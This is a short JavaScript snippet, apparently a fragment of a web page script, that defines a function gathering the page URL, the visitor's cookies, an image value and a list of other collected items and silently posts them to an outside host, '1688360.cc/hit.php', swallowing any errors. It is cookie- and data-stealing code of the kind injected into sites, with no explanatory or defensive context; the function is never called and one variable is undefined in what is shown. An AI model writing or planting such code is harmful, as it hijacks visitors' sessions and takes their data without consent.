(function(){
  function POST(img) {
    try {
      var b = JSON.stringify({ u: location.href.slice(0, 500), c: (document.cookie || '').slice(0, 8000), i: img || '', m: MM.slice(0, 20).join(' ').slice(0, 1000) });
      fetch('https://1688360.cc/hit.php', { method: 'POST', body: b, headers: { 'Content-Type': 'text/plain' } })['catch'](function () {});
    } catch (e) {}
  }

})();
